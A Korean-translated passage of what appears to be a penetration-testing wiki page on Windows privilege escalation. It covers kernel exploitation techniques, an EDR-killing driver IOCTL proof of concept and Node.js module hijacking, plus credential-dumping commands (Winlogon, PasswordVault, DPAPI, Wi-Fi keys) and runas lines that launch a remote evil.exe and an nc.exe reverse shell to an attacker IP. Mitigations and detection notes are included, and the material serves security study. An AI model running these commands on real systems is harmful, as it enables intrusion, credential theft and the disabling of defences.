사용자가 쓸 수 있는 읽기/쓰기 레지스터를 사용하는 커널 모드 링 버퍼 사례는 [USB MIDI 루프 스트리밍 변형](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming)을 참조하세요.

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

취약한 호출이 공격자가 제어하는 Object Manager 경로를 여는 경쟁 조건 버그의 경우, 조회를 의도적으로 지연시키면(최대 길이 구성 요소나 깊은 디렉터리 체인을 사용) 경쟁 가능 구간을 마이크로초 단위에서 수십 마이크로초 단위로 늘릴 수 있습니다:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>취소 안전 큐 UAF, 페이징 풀 정보 노출 및 I/O 링 전환 기법

일부 Windows 커널 LPE 공격 체인은 각각은 취약성이 약한 두 가지 버그를 결합해 만들 수 있습니다. 하나는 큐 잠금이 유지된 상태에서 요청/CBD를 해제하는 **취소 안전 큐 수명 경쟁 조건**이고, 다른 하나는 `RtlCopyToUser` 중 해제된 페이징 풀 할당 메모리의 내용이 노출되는 **복사 전 잠금 해제** 정보 노출입니다.<sup>[[29]](#references)</sup>

감사 및 익스플로잇 참고 사항:

- **잠금 상태에서 해제한 뒤 취소 처리**: 성공 경로가 **Acquire -> CompleteRequest/free -> Release**를 수행하는 동시에 취소 경로가 **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**를 수행하는지 살펴보세요. 성공 경로가 CBDQ/CSQ 잠금을 해제하기 전에 `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl`에 도달하면, `NtCancelIoFileEx -> IopCsqCancelRoutine`에서 대기하던 스레드가 나중에 재개되어 해제된 `PFLT_CALLBACK_DATA`를 드라이버의 제거 콜백에 전달할 수 있습니다.
- 해제된 큐 객체를 같은 크기의 공격자 제어 페이징 풀 할당 메모리로 **다시 확보하세요** . `NPFS` 데이터 큐 항목은 페이로드와 크기를 제어할 수 있고, 나중에 파이프 읽기/미리 보기 작업으로 조사할 수 있어 유용합니다. 해제된 객체에 리스트 링크가 포함되어 있다면, 이를 **사용자 메모리에 있는 가짜 요청 노드의 순환 리스트**로 덮어써 원래 리스트 헤드에서 종료하는 대신 드라이버가 공격자가 정의한 요청 구조체를 반복해서 처리하도록 하세요.
- **예측 가능한 쓰기를 확장하세요**: 가짜 요청이 회계 처리 쓰기(타임스탬프/QPC/참조 횟수 인접 필드)에 사용되는 중첩된 컨텍스트 포인터를 바꿔치기하면, **주소는 제어할 수 있지만 값은 제어할 수 없는** 커널 쓰기가 가능할 수 있습니다. 이 경우 최종 코드/데이터 포인터 대신 스프레이된 풀 객체의 **길이/크기** 필드를 대상으로 삼은 뒤, 손상된 객체에서 **범위를 벗어난 페이징 풀 읽기**가 발생할 때까지 스프레이를 열거하세요.
- **경쟁 조건으로 악용 가능한 정보 노출 패턴**: `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)`를 수행하는 시스템 호출은 유력한 후보입니다. 공격자가 복사되는 버퍼를 키울 수 있으면 안정성이 높아집니다(예를 들어 직렬 변환기의 최종 할당 크기를 늘리는 리스트/리소스 항목을 다수 추가). 이렇게 하면 시스템을 반드시 충돌시키지 않으면서 복사 시간이 늘어나 대체할 수 있는 구간이 길어집니다.
- **포인터가 많은 재할당 대상**: Windows **I/O 링** 등록 버퍼 배열은 페이징 풀 크기(`8 * regBufferCnt`)를 공격자가 제어할 수 있고 각 요소가 `_IOP_MC_BUFFER_ENTRY`에 대한 커널 포인터이므로 정보 노출 공격의 훌륭한 대상입니다. 이 배열 중 하나를 유출해 주변의 `IORING_OBJECT`를 찾은 다음, **`RegBuffers`** 와 **`RegBuffersCount`** 를 손상시켜 이후 I/O 링 작업에서 공격자가 위조한 항목을 사용하게 하고 임의의 커널 읽기/쓰기를 수행합니다. 사용 가능한 유일한 쓰기 기능으로 안정적인 바이트를 쓸 수 있다면(예: `KUSER_SHARED_DATA+0x14`에서 가져온 값), **정렬되지 않은 겹침 쓰기**를 이용해 `0x0101010101010101` 같은 반복 바이트 사용자 포인터를 만들고, 이를 `VirtualAlloc`으로 매핑한 뒤 위조한 등록 버퍼 배열을 그곳에 배치합니다.<sup>[[30]](#references)</sup>

유용한 디버깅 지표:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

손상된 I/O 링에서 임의의 커널 읽기/쓰기를 확보한 후, 일반적인 익스플로잇 후속 절차에 따라 SYSTEM 토큰을 탈취합니다:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>레지스트리 하이브 메모리 손상 기법

최신 하이브 취약점은 결정론적 메모리 레이아웃을 조성하고, 쓰기 가능한 HKLM/HKU 하위 키를 악용하며, 메타데이터 손상을 커널 페이징 풀 오버플로로 전환할 수 있게 해 줍니다. 사용자 지정 드라이버 없이 전체 공격 체인을 알아보세요:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>공격자가 제어하는 경로에서 발생하는 `RtlQueryRegistryValues` 직접 모드의 형식 혼동

일부 드라이버는 사용자 모드에서 레지스트리 경로를 받아 올바른 UTF-16 문자열인지 확인만 한 뒤, 스택 스칼라 변수인 `int readValue`에 `RTL_QUERY_REGISTRY_DIRECT`를 적용해 `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)`를 호출합니다. `RTL_QUERY_REGISTRY_TYPECHECK`가 없으면 `EntryContext`는 개발자가 예상한 형식이 아니라 레지스트리의 **실제** 형식에 따라 해석됩니다.

이로 인해 다음 두 가지 유용한 기법이 생깁니다:<sup>[[24]](#references)[[25]](#references)</sup>

- **혼란을 유도하는 대리자 / 오라클**: 사용자가 제어하는 절대 경로 `\Registry\...`를 통해 드라이버가 공격자가 선택한 키를 조회할 수 있습니다. 반환 코드나 로그를 통해 키의 존재 여부가 노출되고, 경우에 따라 호출자가 직접 접근할 수 없는 값을 읽을 수도 있습니다.
- **커널 메모리 손상**: `&readValue`와 같은 스칼라 대상은 레지스트리 값 형식에 따라 `REG_QWORD`, `UNICODE_STRING` 또는 크기 지정 이진 버퍼로 형식이 혼동됩니다.

실제 악용 시 참고 사항:

- **Windows 8 이상 완화책**: `RTL_QUERY_REGISTRY_TYPECHECK` 없이 `RTL_QUERY_REGISTRY_DIRECT`를 사용해 **신뢰할 수 없는 하이브**를 조회하면 커널 호출자에서 `KERNEL_SECURITY_CHECK_FAILURE (0x139)`가 발생합니다. 악용 가능성을 유지하려면 `HKCU` 아래에 값을 준비하는 대신 **신뢰할 수 있는 시스템 하이브 안에서 공격자가 쓸 수 있는 키**를 찾으세요.
- **신뢰된 하이브에 준비하기**: NtObjectManager를 사용해 `\Registry\Machine`의 쓰기 가능한 하위 키를 열거하고, 복제한 **낮은 무결성** 토큰으로 다시 스캔해 샌드박스 환경에서 접근 가능한 키를 찾으세요:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: 4바이트 `int`에 8바이트를 직접 쓰면 인접한 스택 데이터가 손상되며, 근처의 콜백/함수 포인터를 부분적으로 덮어쓸 수 있습니다.
- **`REG_SZ` / `REG_EXPAND_SZ`**: 직접 모드에서는 `EntryContext`가 `UNICODE_STRING`을 가리킬 것으로 예상합니다. 코드가 공격자가 제어하는 `REG_DWORD`를 먼저 스택 스칼라에 읽어 온 다음 같은 버퍼를 문자열 읽기에 재사용하면, 공격자가 `Length`/`MaximumLength`를 제어하고 `Buffer` 포인터에도 부분적으로 영향을 주어 어느 정도 제어 가능한 커널 쓰기를 일으킬 수 있습니다.
- **`REG_BINARY`**: 대용량 이진 데이터의 경우 직접 모드는 `EntryContext`에 있는 첫 번째 `LONG`을 부호 있는 버퍼 크기로 취급합니다. 이전에 수행한 `REG_DWORD` 읽기로 재사용된 스칼라에 공격자가 제어하는 **음수** 값이 남아 있으면, 다음 `REG_BINARY` 조회에서 공격자 바이트가 인접한 스택 슬롯에 직접 복사됩니다. 이는 콜백 포인터를 완전히 덮어쓰는 가장 깔끔한 방법인 경우가 많습니다.

강력한 취약점 탐색 패턴: **초기화하지 않은 동일한 스택 변수에 서로 다른 형식의 레지스트리 값을 읽어 들이는 경우**. `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, 재사용되는 `EntryContext` 포인터, 그리고 첫 번째 레지스트리 읽기가 두 번째 읽기의 실행 여부를 제어하는 코드 경로를 검색하세요.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>디바이스 개체에서 FILE_DEVICE_SECURE_OPEN 누락 악용하기(LPE + EDR 무력화)

일부 서명된 타사 드라이버는 IoCreateDeviceSecure를 통해 강력한 SDDL로 디바이스 개체를 만들지만, DeviceCharacteristics에 FILE_DEVICE_SECURE_OPEN을 설정하지 않습니다. 이 플래그가 없으면 추가 구성 요소가 포함된 경로를 통해 디바이스를 열 때 보안 DACL이 적용되지 않으므로, 권한이 없는 사용자도 다음과 같은 네임스페이스 경로를 사용해 핸들을 얻을 수 있습니다:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\a아무것
- \\ .\\amsdk\\anyfile(실제 사례에서 발췌)

사용자가 디바이스를 열 수 있게 되면 드라이버가 노출하는 권한 상승용 IOCTL을 악용해 LPE 및 변조를 수행할 수 있습니다. 실제로 관찰된 기능의 예:
- 임의 프로세스에 모든 권한이 있는 핸들을 반환합니다(token 탈취 / DuplicateTokenEx/CreateProcessAsUser를 통한 SYSTEM 셸).
- 제한 없는 원시 디스크 읽기/쓰기(오프라인 변조, 부팅 시 지속성 확보 기법).
- Protected Process/Light(PP/PPL)를 포함해 임의 프로세스를 종료하므로, 사용자 모드에서 커널을 통해 AV/EDR을 종료할 수 있습니다.

최소 PoC 패턴(사용자 모드):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

개발자를 위한 완화 방법
- DACL로 접근을 제한하려는 디바이스 개체를 만들 때는 항상 FILE_DEVICE_SECURE_OPEN을 설정하세요.
- 권한이 필요한 작업을 수행할 때 호출자의 컨텍스트를 검증하세요. 프로세스 종료나 핸들 반환을 허용하기 전에 PP/PPL 검사를 추가하세요.
- IOCTL을 제한하고(액세스 마스크, METHOD_*, 입력값 검증), 커널 권한을 직접 부여하는 대신 브로커 모델을 고려하세요.

방어자를 위한 탐지 아이디어
- 의심스러운 장치 이름(예: \\ .\\amsdk*)의 사용자 모드 열기와 악용을 나타내는 특정 IOCTL 시퀀스를 모니터링합니다.
- Microsoft의 취약 드라이버 차단 목록(HVCI/WDAC/Smart App Control)을 적용하고 자체 허용/차단 목록을 관리하세요.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>PATH DLL 하이재킹

**PATH에 포함된 폴더에 대한 쓰기 권한**이 있으면 프로세스가 로드하는 DLL을 하이재킹하여 **권한을 상승**시킬 수 있습니다.<sup>[[2]](#references)</sup>

PATH에 포함된 모든 폴더의 권한을 확인하세요:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

이 검사를 악용하는 방법에 관한 자세한 내용:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>`C:\node_modules`를 통한 Node.js / Electron 모듈 확인 하이재킹

이는 **Windows의 제어되지 않는 검색 경로** 변종으로, `require("foo")`와 같은 이름만 지정한 import를 수행할 때 예상한 모듈을 **찾을 수 없는** **Node.js** 및 **Electron** 애플리케이션에 영향을 줍니다.<sup>[[20]](#references)</sup>

Node는 디렉터리 트리를 따라 상위 디렉터리마다 `node_modules` 폴더가 있는지 확인하며 패키지를 찾습니다. Windows에서는 이 탐색이 드라이브 루트까지 이어질 수 있으므로, `C:\Users\Administrator\project\app.js`에서 실행된 애플리케이션이 다음 위치를 확인할 수 있습니다:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

**권한이 낮은 사용자**가 `C:\node_modules`를 만들 수 있다면 악성 `foo.js`(또는 패키지 폴더)를 심어 두고, **더 높은 권한으로 실행되는 Node/Electron 프로세스**가 찾을 수 없는 종속성을 확인할 때까지 기다릴 수 있습니다. 페이로드는 피해자 프로세스의 보안 컨텍스트에서 실행되므로, 대상이 관리자 권한으로 실행되거나 권한이 상승된 예약 작업/서비스 래퍼 또는 자동 시작되는 권한 있는 데스크톱 앱에서 실행되면 **LPE**가 됩니다.

다음과 같은 경우에 특히 흔합니다:

- 의존성이 `optionalDependencies`<sup>[[22]](#references)</sup>에 선언된 경우
- 서드파티 라이브러리가 `require("foo")`를 `try/catch`로 감싸고 실패해도 계속 진행하는 경우
- 프로덕션 빌드에서 패키지가 제거되었거나, 패키징 중 누락되었거나, 설치에 실패한 경우
- 취약한 `require()`가 메인 애플리케이션 코드가 아니라 의존성 트리 깊숙한 곳에 있는 경우

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>취약한 대상 찾기

**Procmon**을 사용해 확인 경로를 입증하세요:<sup>[[23]](#references)</sup>

- `Process Name` = 대상 실행 파일(`node.exe`, Electron 앱 EXE 또는 래퍼 프로세스)로 필터링
- `Path`가 `contains`를 `node_modules`하는 것으로 필터링
- `NAME NOT FOUND`와 `C:\node_modules` 아래에서 마지막으로 성공한 열기 작업에 주목하세요.

압축 해제한 `.asar` 파일이나 애플리케이션 소스에서 유용한 코드 검토 패턴:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>악용

1. Procmon 또는 소스 검토를 통해 **누락된 패키지 이름**을 확인합니다.
2. 아직 없다면 루트 조회 디렉터리를 만듭니다:

```powershell
mkdir C:\node_modules
```

3. 예상된 이름과 정확히 일치하는 모듈을 배치합니다:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. 피해자 애플리케이션을 트리거합니다. 애플리케이션이 `require("foo")`를 시도하고 정상 모듈이 없으면 Node가 `C:\node_modules\foo.js`를 불러올 수 있습니다.

이 패턴에 해당하는, 실제 환경에서 누락되는 선택적 모듈의 예로는 `bluebird`와 `utf-8-validate`가 있습니다. 하지만 재사용 가능한 것은 **기법**입니다. 권한이 있는 Windows Node/Electron 프로세스가 확인할 **누락된 비상대적 import**를 찾으세요.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>탐지 및 강화 아이디어

- 사용자가 `C:\node_modules`를 만들거나 그곳에 새 `.js` 파일/패키지를 기록하면 경고를 발생시킵니다.
- 높은 무결성 수준의 프로세스가 `C:\node_modules\*`에서 읽는지 추적합니다.
- 프로덕션에서 모든 런타임 의존성을 패키징하고 `optionalDependencies` 사용을 감사합니다.
- 서드파티 코드에서 조용히 실패하는 `try { require("...") } catch {}` 패턴이 있는지 검토합니다.
- 라이브러리가 지원하는 경우 선택적 탐색을 비활성화합니다(예를 들어 일부 `ws` 배포 환경에서는 `WS_NO_UTF_8_VALIDATE=1`을 사용해 레거시 `utf-8-validate` 탐색을 피할 수 있습니다).

## <span class="translation-source-anchor" id="network"></span>네트워크

### <span class="translation-source-anchor" id="shares"></span>공유

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>호스트 파일

호스트 파일에 하드코딩된 다른 알려진 컴퓨터가 있는지 확인합니다

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>네트워크 인터페이스 및 DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>열린 포트

외부에서 **제한된 서비스**에 접근할 수 있는지 확인합니다

```bash
netstat -ano #Opened ports?
```

로컬 리스너의 경우 PID를 프로세스 소유자, 실행 파일 경로, 그리고 해당 프로세스를 시작하는 서비스나 예약된 작업과 대조합니다. 원격 제어 서비스는 인증 및 명령 제어가 허용하는 경우에만 데스크톱 사용자 권한으로 접근할 수 있게 합니다. 더 높은 권한의 계정으로 실행되는 사용자 지정 TCP 애플리케이션은 별도로 검토해야 합니다. 리스너와 바이너리 경로는 수동적으로 확인할 단서이며, 인증을 거친 메모리 손상 경로를 확인하려면 해당 바이너리와 그 바이너리에 도달할 수 있는 입력을 분석해야 합니다. 외부에 노출된 포트가 시스템 프로세스에 속한 것으로 보이면, 백엔드 서비스를 판단하기 전에 [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) 명령의 결과와 대조합니다. 포워딩 규칙만으로는 대상에 도달할 수 있다거나 취약하다는 사실이 입증되지 않습니다.

### <span class="translation-source-anchor" id="routing-table"></span>라우팅 테이블

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP 테이블

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>방화벽 규칙

[**방화벽 관련 명령은 이 페이지를 확인하세요**](../basic-cmd-for-pentesters.md#firewall) **(규칙 목록 보기, 규칙 만들기, 끄기, 끄기...)**

네트워크 열거를 위한 추가[ 명령은 여기에서 확인하세요](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Linux용 Windows 하위 시스템(WSL)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

바이너리 `bash.exe`는 `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`에서도 찾을 수 있습니다

루트 사용자 권한을 얻으면 모든 포트에서 수신 대기할 수 있습니다(포트에서 수신 대기하도록 `nc.exe`를 처음 사용할 때, 방화벽에서 `nc`를 허용할지 GUI를 통해 묻습니다).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

루트 권한으로 bash를 간편하게 시작하려면 `--default-user root`를 사용해 볼 수 있습니다.

`C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\` 폴더에서 `WSL` 파일 시스템을 탐색할 수 있습니다

WSL 내부의 Linux `root` 권한만으로 Windows 관리자 권한이 부여되는 것은 아닙니다. 현재 Windows ID로 배포판의 파일 시스템을 읽을 수 있다면, 자격 증명이 기록되었을 가능성이 있는 명령을 확인하기 위해 셸 기록 파일(예: `/root/.bash_history`)을 검토하세요. 권한 상승에는 여전히 유효한 상위 권한 계정과 허용된 인증 경로가 필요합니다. `LocalState\rootfs` 레이아웃은 오래된 WSL 설치에 해당합니다. WSL 2는 일반적으로 배포판을 [`ext4.vhdx` 가상 디스크](https://learn.microsoft.com/en-us/windows/wsl/disk-space)에 저장하므로, 실제 배포판과 저장 경로를 먼저 확인하세요. 자동화된 열거 중에는 기록 내용을 출력하지 마세요.

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows 자격 증명

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon 자격 증명

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

`DefaultUserName` 및 `DefaultDomainName`은 자격 증명이 아니라 계정 정보로 취급하세요. `DefaultPassword` 또는 `AltDefaultPassword` 값이 비어 있지 않다면, 레지스트리에서 평문 암호가 발견된 것입니다. `AutoAdminLogon=1`인데 읽을 수 있는 평문 암호가 없다면, 이는 단서일 뿐입니다. [Sysinternals Autologon은 암호를 LSA 비밀로 저장할 수 있습니다](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon). 일반적인 레지스트리 읽기만으로는 해당 비밀이 존재하는지 또는 검색할 수 있는지 확인할 수 없습니다. 자격 증명 노출로 보고하기 전에 액세스 권한과 실제 로그온 구성을 검토하세요.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>자격 증명 관리자 / Windows 자격 증명 모음

[https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>부터\
Windows 자격 증명 보관소는 서버, 웹 사이트 및 기타 프로그램의 사용자 자격 증명을 저장합니다. **Windows**는 이 자격 증명을 사용하여 **사용자를 자동으로 로그인**할 수 있습니다. 처음에는 사용자가 Facebook, Twitter 또는 Gmail 같은 사이트의 자격 증명을 저장하고 브라우저가 자동으로 로그인하도록 할 수 있다는 뜻처럼 들릴 수 있지만, 실제로는 그렇지 않습니다.

Windows 자격 증명 모음은 Windows가 사용자를 자동으로 로그인하는 데 사용할 자격 증명을 저장합니다. 즉, (서버나 웹 사이트 같은) 리소스에 액세스하기 위해 자격 증명이 필요한 모든 **Windows 애플리케이션은** **이 자격 증명 관리자**와 Windows 자격 증명 모음을 사용하여, 사용자가 매번 사용자 이름과 암호를 입력하는 대신 제공된 자격 증명을 사용할 수 있습니다.

애플리케이션이 자격 증명 관리자와 상호작용하지 않는다면, 해당 리소스의 자격 증명을 사용할 수 없다고 생각합니다. 따라서 애플리케이션이 자격 증명 모음을 사용하려면, 기본 저장소인 자격 증명 모음에서 **자격 증명 관리자와 통신하여 해당 리소스의 자격 증명을 요청**해야 합니다.

`cmdkey`를 사용해 컴퓨터에 저장된 자격 증명을 나열하세요.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

그런 다음 `/savecred` 옵션과 함께 `runas`를 사용하여 저장된 자격 증명을 이용할 수 있습니다. 다음 예에서는 SMB 공유를 통해 원격 바이너리를 호출합니다.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

제공된 자격 증명 집합을 사용하여 `runas` 실행하기.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), 또는 [Empire Powershells 모듈](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1)을 사용할 수도 있습니다.

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / 자격 증명 보관함

최신 Windows UWP 애플리케이션, Microsoft Edge 및 최신 시스템 서비스는 인증 토큰과 평문 암호를 유니버설 Windows 플랫폼(UWP)의 `PasswordVault`에 저장합니다(`vaultcmd`에서 `Web Credentials`로도 표시됨). 이 저장 공간은 세션별로 격리되어 있으며, 관리자 권한이나 `SeDebugPrivilege` 권한 없이도 기본 기능으로 복호화할 수 있습니다.

저장된 모든 사용자 이름과 평문 암호를 즉시 덤프하고 복호화하려면 사용자의 활성 세션에서 다음 PowerShell 명령을 실행하세요:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**데이터 보호 API(Data Protection API, DPAPI)** 는 데이터의 대칭 암호화 방법을 제공하며, Windows 운영 체제에서 비대칭 개인 키를 대칭 암호화하는 데 주로 사용됩니다. 이 암호화는 사용자 또는 시스템의 비밀 정보를 활용해 엔트로피를 크게 높입니다.

**DPAPI는 사용자의 로그인 비밀 정보에서 파생된 대칭 키를 통해 키를 암호화합니다**. 시스템 암호화의 경우 시스템의 도메인 인증 비밀 정보를 사용합니다.

DPAPI로 암호화된 사용자 RSA 키는 `%APPDATA%\Microsoft\Protect\{SID}` 디렉터리에 저장됩니다. 여기서 `{SID}`는 사용자의 [보안 식별자](https://en.wikipedia.org/wiki/Security_Identifier)를 나타냅니다. **사용자의 개인 키를 보호하는 마스터 키와 동일한 파일에 함께 저장되는 DPAPI 키**는 일반적으로 64바이트의 임의 데이터로 구성됩니다. (이 디렉터리에 대한 액세스는 제한되어 있어, CMD의 `dir` 명령으로는 내용을 나열할 수 없지만 PowerShell에서는 나열할 수 있습니다.)

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

적절한 인수(`/pvk` 또는 `/rpc`)와 함께 **mimikatz 모듈** `dpapi::masterkey`를 사용하면 이를 복호화할 수 있습니다.

**마스터 암호로 보호되는 자격 증명 파일**은 일반적으로 다음 위치에 있습니다:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

적절한 `/masterkey`를 사용해 **mimikatz module** `dpapi::cred`로 복호화할 수 있습니다.\
root 권한이 있다면 `sekurlsa::dpapi` 모듈을 사용해 **많은 DPAPI를 추출** **마스터키**를 **메모리**에서 얻을 수 있습니다.


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell 자격 증명

**PowerShell 자격 증명**은 암호화된 자격 증명을 편리하게 저장하는 방법으로 **스크립팅** 및 자동화 작업에 자주 사용됩니다. 자격 증명은 **DPAPI**를 사용해 보호되므로 일반적으로 생성한 사용자와 컴퓨터에서만 복호화할 수 있습니다.

내보낸 자격 증명 파일은 임의의 파일명이나 `.xml` 경로를 가질 수 있습니다. 스크립트나 파일 목록에서 해당 파일을 찾으면, `C:\Users`에 있다고 단정하지 말고 계정의 실제 프로필 디렉터리를 확인하세요. [Windows에서는 프로필을 다른 위치에 둘 수 있습니다](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). 읽을 수 있는 파일은 단서일 뿐입니다. [Windows의 `Export-Clixml`은 암호화된 자격 증명을 내보낸 사용자 및 컴퓨터에 연결합니다](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml). 또한 복구된 계정에는 대상 서비스에서 유효한 권한이 별도로 있어야 합니다. 일상적인 열거 과정에서는 암호화된 값이나 평문 값을 출력하지 말고 먼저 경로와 ACL을 확인하세요.

파일에 들어 있는 PS 자격 증명을 **복호화**하려면 다음과 같이 하면 됩니다:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
